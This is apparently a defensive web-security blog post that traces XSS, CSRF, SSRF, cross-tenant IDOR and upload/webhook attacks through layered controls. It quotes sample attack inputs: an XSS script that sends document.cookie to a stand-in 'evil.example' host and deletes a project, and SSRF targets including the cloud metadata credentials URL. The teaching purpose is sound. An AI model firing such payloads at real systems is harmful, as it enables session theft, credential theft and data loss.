---
title: "End-to-end defence in action: tracing five real attacks across a modern web stack"
date: 2026-12-31
summary: Tracing five concrete attack chains — XSS, CSRF, SSRF, cross-tenant IDOR and tampering, and malicious uploads and forged webhooks — across Prevent, Block in real time, and Detect and respond, plus what breaks if a single layer is removed.
series: web-security
order: 506
part: Verify, detect and respond
draft: false
---

**What you'll learn:** how every control in this series works together across five realistic SaaS attack chains, what breaks when a single defensive layer is removed, how to choose fail-closed vs. fail-open behaviour under distributed failure, and how CI verifies the stack end to end.

Individual security controls look neat in isolation, yet real attackers chain gaps across the browser, edge, API, worker, and database. Here is the complete reference stack built across this series:

![End-to-end defence-in-depth reference stack across browser, edge, tunnel, BFF, API, worker, storage, and observability](diagram:end-to-end-defence-stack)

Below we trace **five real attacks** through all three stages of [defence in depth](/blog/defence-in-depth-three-stages) — **Stage 1 · Prevent**, **Stage 2 · Block in real time**, and **Stage 3 · Detect and respond** — and examine what breaks if one layer is removed.

---

## Attack 1: Cross-Site Scripting (XSS) injection

- **How the attacker strikes:** Saves a crafted project name or query string such as `Acme"><script>fetch("https://evil.example/steal?c="+document.cookie);fetch("/api/projects/123",{method:"DELETE"})</script>`.
- **Without defence:** The browser executes the script in your origin, steals `localStorage` tokens, or deletes projects as the victim.
- **Stage 1 · Prevent:** React escapes text nodes automatically; JSON-LD escapes `<` as `\u003c`; ESLint/Semgrep flags new `dangerouslySetInnerHTML` usage; CI runs a Playwright XSS probe plus OWASP Zed Attack Proxy (ZAP) passive scanning (see [XSS from first principles](/blog/xss-from-first-principles)).
- **Stage 2 · Block in real time:**
  - Server-Side Rendered (SSR) routes enforce [Strict Content Security Policy (CSP)](/blog/strict-csp-vs-allowlists) with `script-src 'nonce-<random>' 'strict-dynamic'` — the per-request nonce cannot be guessed.
  - Static Site Generated (SSG) routes enforce `script-src 'sha256-...' 'strict-dynamic'` — the injected script's hash does not match.
  - Session tokens live in an `HttpOnly` cookie behind the [Backend-for-Frontend (BFF)](/blog/cookies-tokens-and-bff), invisible to `document.cookie`.
- **Stage 3 · Detect & respond:** Browser CSP violation reports (`report-to`) surface blocked attempts the backend never sees; the postmortem fixes escaping and adds a Playwright regression test.
- **If one layer is removed:** If an escaping bug slips through Stage 1, Strict CSP still blocks execution. If CSP is also absent, `HttpOnly` cookies still prevent offline token theft, though an in-session script can still act while the tab stays open.

---

## Attack 2: Cross-Site Request Forgery (CSRF)

- **How the attacker strikes:** Lures a signed-in victim to `https://evil.example`, which auto-submits a hidden `<form method="POST">` targeting `https://app.example.com/api/projects/123/delete`.
- **Without defence:** The browser attaches the victim's session cookie automatically and the server deletes the project.
- **Stage 1 · Prevent:** Session cookies enforce `HttpOnly; Secure; SameSite=Lax`, and CI tests send spoofed `Origin: https://evil.example` and `Sec-Fetch-Site: cross-site` headers expecting `403 Forbidden` (see [CSRF, CORS, and SameSite](/blog/csrf-cors-and-samesite)).
- **Stage 2 · Block in real time:** The browser withholds `SameSite=Lax` cookies on cross-site state changes, *and* the BFF rejects mismatched `Sec-Fetch-Site`/`Origin` headers with `403` before reaching the API. Irreversible deletes also require a JSON confirmation body (`{"confirmName": "Acme"}`), which HTML forms cannot send as `application/json`.
- **Stage 3 · Detect & respond:** Spikes in `boundary_rejected` (`csrf_cross_site`) logs trigger Grafana/Loki alerts, flagging a broken client or active CSRF probing.
- **If one layer is removed:** If a sibling subdomain (`docs.example.com`) is compromised, `SameSite=Lax` still sends the cookie because it is same-site. The BFF's exact `Origin` allowlist (`https://app.example.com`) and JSON confirmation check still block the forged delete.

---

## Attack 3: Server-Side Request Forgery (SSRF)

- **How the attacker strikes:** Submits `http://169.254.169.254/latest/meta-data/iam/security-credentials/`, `http://127.0.0.1:6379`, a `302` redirect to a private IP, or a DNS-rebinding domain to a webhook-test or URL-preview endpoint.
- **Without defence:** The backend proxies into the private network, stealing temporary cloud Identity and Access Management (IAM) credentials or probing Redis and PostgreSQL.
- **Stage 1 · Prevent:** A single `publicFetch` helper allows only `http:`/`https:`, validates resolved IPs at socket connection time against private, loopback, and link-local Classless Inter-Domain Routing (CIDR) ranges, handles redirects manually, and enforces timeouts and byte caps (see [Preventing SSRF](/blog/preventing-ssrf)). CI tests every blocked CIDR and redirect hop.
- **Stage 2 · Block in real time:** `publicFetch` aborts the socket before connecting. Even if bypassed, **Instance Metadata Service version 2 (IMDSv2)** blocks plain `GET` metadata reads, internal databases require authentication, and outbound-only tunnels expose zero inbound HTTP ports.
- **Stage 3 · Detect & respond:** Blocked probes emit `boundary_rejected` (`ssrf_blocked_cidr`) logs; AWS CloudTrail alerts on unexpected IAM credential usage.
- **If one layer is removed:** If a developer accidentally calls raw `fetch()` instead of `publicFetch`, IMDSv2 blocks instant AWS credential theft and database passwords stop unauthenticated Redis/PostgreSQL commands while egress logs expose the bug.

---

## Attack 4: Cross-tenant IDOR and mutating immutable history

- **How the attacker strikes:** Signs in as Tenant B, swaps the URL ID to Tenant A's `project_id`/`version_id`/`token_id`, or sends `PATCH`/`DELETE` to an immutable published snapshot.
- **Without defence:** Tenant B reads or deletes Tenant A's private data (OWASP API Security Top 10 #1) or silently alters historical audit records.
- **Stage 1 · Prevent:** Every query scopes `WHERE id = $1 AND tenant_id = $2` from the verified session; PostgreSQL uses a least-privilege role, optional Row-Level Security (RLS), and immutability triggers allowing controlled deletion only via narrow `SECURITY DEFINER` functions (see [AuthN, AuthZ, and IDOR](/blog/authn-authz-and-idor) and [Database-level integrity](/blog/database-level-integrity)). CI tests every resource cross-tenant (`404`) and raw SQL `UPDATE` trigger rejection.
- **Stage 2 · Block in real time:** Foreign IDs return `404 Not Found` (preventing enumeration); mutating endpoints return `405 Method Not Allowed`; DB triggers abort illegal `UPDATE`/`DELETE`; SHA-256 read verification rejects tampered files (`500`).
- **Stage 3 · Detect & respond:** Alerts watch per-`tenant_id` `404` probing spikes and any `integrity_mismatch` event; rehearsed Point-in-Time Recovery (PITR) backups restore clean state after corruption.
- **If one layer is removed:** If a handler omits `AND tenant_id = $2`, PostgreSQL RLS still hides foreign rows, and immutability triggers still block silent history rewrites.

---

## Attack 5: Malicious file uploads and forged webhooks

- **How the attacker strikes:**
  - Uploads an executable renamed `.png`, a Scalable Vector Graphics (SVG) file with `<script>` or `<image href=...>`, or a 50,000 × 50,000 px decompression bomb to trigger an Out-of-Memory (OOM) crash in the worker.
  - Sends forged payment or email-bounce events to the public webhook endpoint to spoof upgrades or suppress victim emails.
- **Without defence:** Worker OOM crashes cause a Denial of Service (DoS), raw SVGs trigger Stored XSS, and forged webhooks corrupt billing or account state.
- **Stage 1 · Prevent:** The proxy caps uploads (10 MB), the API checks magic bytes and sanitizes SVGs, the decoder caps total pixels, and files store write-once by SHA-256 hash (see [Handling untrusted uploads](/blog/handling-untrusted-uploads)). Webhooks use a dedicated path with `Idempotency-Key`/`event_id` deduplication (see [Webhook security](/blog/webhook-security)). CI tests disguised executables, malicious SVGs, invalid signatures, and missing origin secrets.
- **Stage 2 · Block in real time:** Bad files fail before touching storage; forged webhooks fail the edge origin-secret header, cryptographic signature verification (Hash-based Message Authentication Code (HMAC) or RSA on raw bytes), and replay timestamp window. Duplicates hit a `UNIQUE` constraint and become no-ops.
- **Stage 3 · Detect & respond:** Alerts watch `boundary_rejected` (`invalid_origin_secret`, `invalid_webhook_signature`), worker OOM restarts, and bounce spikes; scheduled reconciliation catches missed legitimate events.
- **If one layer is removed:** If the origin URL or origin-secret header leaks, raw-body cryptographic signature verification still rejects every forged webhook.

---

## Resilience trade-offs: fail closed vs. fail open

In distributed systems — where network partitions are inevitable under the **Consistency, Availability, and Partition Tolerance (CAP) theorem** — every control must define its failure mode when dependencies are unreachable:

- **Fail closed (deny by default):** Auth checks, `tenant_id` authorization, webhook signature verification, and SSRF IP validation must always fail closed. Returning `503 Service Unavailable` beats leaking cross-tenant data during an outage.
- **Degrade gracefully (bounded fail open):** Distributed Redis rate-limit counters or non-critical telemetry can fall back to conservative in-memory limits during a Redis blip, preventing a cache outage from taking down the entire product while still capping abuse.

## Summary matrix: how the three stages cover every attack

| Attack | Stage 1 · Prevent (Design + CI) | Stage 2 · Block in real time | Stage 3 · Detect & respond |
| --- | --- | --- | --- |
| **1. XSS** | Escaping, JSON-LD `\u003c`, Playwright e2e, ZAP | Strict CSP (Nonce / Hash) + `HttpOnly` cookie | CSP `report-to` alerts + patch & regression test |
| **2. CSRF** | `SameSite=Lax`, cross-site origin e2e test | Browser `SameSite` + BFF `403` + JSON confirm | `boundary_rejected` (`csrf_cross_site`) spike |
| **3. SSRF** | `publicFetch` IP check + CIDR/redirect tests | Socket IP block + IMDSv2 + private network | SSRF rejection logs + CloudTrail IAM watch |
| **4. IDOR / Tampering** | `tenant_id` SQL, RLS/triggers, cross-tenant `404` e2e | `404`/`405` + DB triggers + SHA-256 read verify | `404` spike & `integrity_mismatch` + PITR drills |
| **5. Uploads / Webhooks** | Magic bytes, SVG sanitizer, raw-body signing tests | Size/pixel caps + origin secret + HMAC/RSA + dedupe | Signature/bounce/OOM alerts + reconciliation |

> [!PRINCIPLE] Core principle
> Strong web security is never one clever feature — it is boring, independent, verifiable layers working together: prevent bugs in design and CI, block attacks automatically at every boundary (failing closed on auth and integrity), and observe every layer so nothing fails silently.
